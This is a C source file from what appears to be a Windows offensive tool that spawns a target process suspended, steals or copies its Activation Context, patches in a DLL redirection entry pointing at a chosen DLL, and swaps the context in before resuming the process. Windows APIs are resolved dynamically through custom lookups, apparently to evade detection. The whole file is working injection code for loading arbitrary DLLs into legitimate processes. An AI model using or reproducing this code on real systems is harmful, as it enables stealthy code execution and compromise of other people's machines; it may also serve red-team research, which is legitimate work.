#include <Windows.h>
#include <stdio.h>
#include <stdlib.h>

#include "spawn.h"
#include "..\common\dynamic_resolution.h"
#include "..\common\c_runtime.h"
#include "..\common\ntdefs.h"
#include "..\common\actctx.h"
#include "..\common\process_utils.h"
#include "..\common\payload_gate.h"

typedef struct _SPAWN_API {
    fnCreateProcessW createProcess;
    fnResumeThread resumeThread;
    fnNtReadVirtualMemory readMemory;
    fnNtQueryInformationProcess queryProcess;
    fnNtQuerySystemInformation querySystem;
    fnNtOpenProcess openProcess;
    fnNtCreateSection createSection;
    fnNtMapViewOfSection mapView;
    fnNtUnmapViewOfSection unmapView;
} SPAWN_API;

typedef enum _SPAWN_PATCH_MODE {
    SpawnPatchOrAdd,
    SpawnAddOnly,
    SpawnPatchExisting
} SPAWN_PATCH_MODE;

static BOOL resolve_spawn_api(SPAWN_API* api)
{
    if (!api) return FALSE;
    ZeroMemory(api, sizeof(*api));

    HMODULE kernel32 = phantom_GetModuleHandleW(L"kernel32.dll");
    HMODULE ntdll = phantom_GetModuleHandleW(L"ntdll.dll");
    if (!kernel32 || !ntdll) {
        fprintf(stderr, "[ERROR] Could not resolve kernel32.dll/ntdll.dll.\n");
        return FALSE;
    }

    api->createProcess = (fnCreateProcessW)phantom_GetProcAddressA(kernel32, "CreateProcessW");
    api->resumeThread = (fnResumeThread)phantom_GetProcAddressA(kernel32, "ResumeThread");
    api->readMemory = (fnNtReadVirtualMemory)phantom_GetProcAddressA(ntdll, "NtReadVirtualMemory");
    api->queryProcess = (fnNtQueryInformationProcess)phantom_GetProcAddressA(ntdll, "NtQueryInformationProcess");
    api->querySystem = (fnNtQuerySystemInformation)phantom_GetProcAddressA(ntdll, "NtQuerySystemInformation");
    api->openProcess = (fnNtOpenProcess)phantom_GetProcAddressA(ntdll, "NtOpenProcess");
    api->createSection = (fnNtCreateSection)phantom_GetProcAddressA(ntdll, "NtCreateSection");
    api->mapView = (fnNtMapViewOfSection)phantom_GetProcAddressA(ntdll, "NtMapViewOfSection");
    api->unmapView = (fnNtUnmapViewOfSection)phantom_GetProcAddressA(ntdll, "NtUnmapViewOfSection");

    if (!api->createProcess || !api->resumeThread || !api->readMemory ||
        !api->queryProcess || !api->querySystem || !api->openProcess ||
        !api->createSection || !api->mapView || !api->unmapView) {
        fprintf(stderr, "[ERROR] Dynamic NT function resolution failed.\n");
        return FALSE;
    }
    return TRUE;
}

static void terminate_suspended_process(PROCESS_INFORMATION* pi, const char* reason)
{
    if (pi && pi->hProcess) TerminateProcess(pi->hProcess, 1);
    fprintf(stderr, "[ERROR] Terminated suspended target after %s.\n", reason);
}

static BOOL create_suspended_target(const SPAWN_API* api,
                                    const WCHAR* targetPath,
                                    PROCESS_INFORMATION* pi)
{
    if (!api || !targetPath || !pi) return FALSE;
    ZeroMemory(pi, sizeof(*pi));

    WCHAR* commandLine = phantom_build_quoted_command_line(targetPath);
    if (!commandLine) {
        fprintf(stderr, "[ERROR] Could not build a quoted command line for '%ls'.\n", targetPath);
        return FALSE;
    }

    STARTUPINFOW startup;
    ZeroMemory(&startup, sizeof(startup));
    startup.cb = sizeof(startup);

    BOOL created = api->createProcess(
        targetPath,
        commandLine,
        NULL,
        NULL,
        FALSE,
        CREATE_SUSPENDED,
        NULL,
        NULL,
        &startup,
        pi);
    DWORD error = GetLastError();
    free(commandLine);

    if (!created) {
        fprintf(stderr, "[ERROR] CreateProcessW failed for '%ls': %lu\n", targetPath, error);
        return FALSE;
    }

    printf("[SUCCESS] Suspended target created: PID %lu.\n", pi->dwProcessId);
    return TRUE;
}

static BOOL hijack_resume_or_terminate(const SPAWN_API* api,
                                       PROCESS_INFORMATION* pi,
                                       void* blob,
                                       SIZE_T blobSize)
{
    if (!api || !pi || !blob) return FALSE;

    BOOL commitStarted = FALSE;
    NTSTATUS status = HijackActCtx(
        api->readMemory,
        api->createSection,
        api->mapView,
        api->unmapView,
        api->queryProcess,
        pi->hProcess,
        blob,
        blobSize,
        &commitStarted);
    if (!NT_SUCCESS(status)) {
        fprintf(stderr, "[ERROR] HijackActCtx failed: 0x%08lX (commitStarted=%s).\n",
                (unsigned long)status, commitStarted ? "yes" : "no");
        terminate_suspended_process(pi, "Activation Context replacement failure");
        return FALSE;
    }

    DWORD resumeResult = api->resumeThread(pi->hThread);
    if (resumeResult == (DWORD)-1) {
        fprintf(stderr, "[ERROR] ResumeThread failed: %lu\n", GetLastError());
        terminate_suspended_process(pi, "ResumeThread failure");
        return FALSE;
    }

    printf("[SUCCESS] Target PID %lu resumed.\n", pi->dwProcessId);
    PrintLoadedModulesForHandle(pi->hProcess, pi->dwProcessId);
    return TRUE;
}

static void close_process_information(PROCESS_INFORMATION* pi)
{
    if (!pi) return;
    if (pi->hThread) CloseHandle(pi->hThread);
    if (pi->hProcess) CloseHandle(pi->hProcess);
    ZeroMemory(pi, sizeof(*pi));
}

static BOOL copy_and_patch_context(
    const SPAWN_API* api,
    HANDLE sourceProcess,
    const WCHAR* dllName,
    const WCHAR* dllPath,
    SPAWN_PATCH_MODE mode,
    BYTE** blob,
    ULONG* blobSize)
{
    SIZE_T copiedSize = 0;
    BYTE* copied = (BYTE*)CopyRemoteActCtxByHandle(
        api->queryProcess, api->readMemory, sourceProcess, &copiedSize);
    if (!copied) return FALSE;
    if (copiedSize > MAXDWORD) {
        fprintf(stderr, "[ERROR] Activation Context is too large.\n");
        HeapFree(GetProcessHeap(), 0, copied);
        return FALSE;
    }

    BOOL contains = ActCtxContainsDllEntry(copied, (ULONG)copiedSize, dllName);
    if (mode == SpawnPatchExisting && !contains) {
        fprintf(stderr, "[ERROR] '%ls' is not present in the DLL redirection section.\n", dllName);
        HeapFree(GetProcessHeap(), 0, copied);
        return FALSE;
    }
    if (mode == SpawnAddOnly && contains) {
        fprintf(stderr, "[ERROR] '%ls' already exists; use patch-entry instead.\n", dllName);
        HeapFree(GetProcessHeap(), 0, copied);
        return FALSE;
    }

    ULONG newSize = (ULONG)copiedSize;
    BOOL patched = (mode == SpawnAddOnly)
        ? AddDllRedirectionEntry(&copied, &newSize, dllName, dllPath)
        : PatchOrAddDllRedirection(&copied, &newSize, dllName, dllPath);
    if (!patched) {
        HeapFree(GetProcessHeap(), 0, copied);
        return FALSE;
    }

    ParseDllRedirections(copied, newSize);
    *blob = copied;
    *blobSize = newSize;
    return TRUE;
}

static BOOL spawn_steal_context(
    const WCHAR* targetPath,
    const WCHAR* dllName,
    const WCHAR* dllPath,
    const WCHAR* stealFrom)
{
    SPAWN_API api;
    if (!PayloadGateCheck(targetPath, dllName, dllPath)) return FALSE;
    if (!resolve_spawn_api(&api)) return FALSE;

    HANDLE donor = GetProcessHandleByName(
        api.querySystem, api.openProcess, stealFrom, 0,
        PROCESS_VM_READ | PROCESS_QUERY_INFORMATION);
    if (!donor) return FALSE;

    BYTE* blob = NULL;
    ULONG blobSize = 0;
    BOOL ready = copy_and_patch_context(
        &api, donor, dllName, dllPath, SpawnPatchOrAdd, &blob, &blobSize);
    CloseHandle(donor);
    if (!ready) return FALSE;

    PROCESS_INFORMATION pi;
    BOOL result = create_suspended_target(&api, targetPath, &pi);
    if (result) result = hijack_resume_or_terminate(&api, &pi, blob, blobSize);
    close_process_information(&pi);
    HeapFree(GetProcessHeap(), 0, blob);
    return result;
}

static BOOL spawn_own_context(
    const WCHAR* targetPath,
    const WCHAR* dllName,
    const WCHAR* dllPath,
    BOOL patchOnly)
{
    SPAWN_API api;
    if (!PayloadGateCheck(targetPath, dllName, dllPath)) return FALSE;
    if (!resolve_spawn_api(&api)) return FALSE;

    PROCESS_INFORMATION pi;
    if (!create_suspended_target(&api, targetPath, &pi)) return FALSE;

    BYTE* blob = NULL;
    ULONG blobSize = 0;
    BOOL ready = copy_and_patch_context(
        &api, pi.hProcess, dllName, dllPath,
        patchOnly ? SpawnPatchExisting : SpawnAddOnly,
        &blob, &blobSize);

    BOOL result = FALSE;
    if (ready)
        result = hijack_resume_or_terminate(&api, &pi, blob, blobSize);
    else
        terminate_suspended_process(&pi, "Activation Context preparation failure");

    if (blob) HeapFree(GetProcessHeap(), 0, blob);
    close_process_information(&pi);
    return result;
}

BOOL modeSpawn(const WCHAR* submode,
               const WCHAR* target,
               const WCHAR* dllName,
               const WCHAR* dllPath,
               const WCHAR* stealFrom)
{
    if (!submode || !target || !dllName || !dllPath) return FALSE;
    if (wcscmp(submode, L"steal-context") == 0)
        return stealFrom && spawn_steal_context(target, dllName, dllPath, stealFrom);
    if (wcscmp(submode, L"add-entry") == 0)
        return spawn_own_context(target, dllName, dllPath, FALSE);
    if (wcscmp(submode, L"patch-entry") == 0)
        return spawn_own_context(target, dllName, dllPath, TRUE);
    return FALSE;
}
